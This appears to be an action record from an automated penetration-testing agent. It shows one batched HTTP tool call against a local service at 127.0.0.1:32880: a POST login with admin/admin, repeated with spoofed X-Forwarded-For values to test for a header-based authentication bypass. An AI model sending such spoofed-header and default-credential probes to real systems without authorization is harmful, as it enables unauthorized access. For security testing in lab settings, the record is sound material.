# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 任一响应与3178字节基线差异即header认证绕过成立，全部一致则收口","directly_call_identifier":"xff_header_auth_bypass","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32880","concurrent":2,"max-body-size":2048,"method":"POST","packet":"\u003c|TOOL_PARAM_packet_[current-nonce]|\u003ePOST /index.php HTTP/1.1\nHost: 127.0.0.1:32880\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\nContent-Type: application/x-www-form-urlencoded\nX-Forwarded-For: {{PATH}}\n\nusername=admin\u0026password=admin\n\u003c|TOOL_PARAM_packet_END_[current-nonce]|\u003e","paths":"\u003c|TOOL_PARAM_paths_[current-nonce]|\u003e127.0.0.1\nlocalhost\n::1\nadmin\n10.0.0.1\n\u003c|TOOL_PARAM_paths_END_[current-nonce]|\u003e","redirect-times":0,"timeout":10}}
```

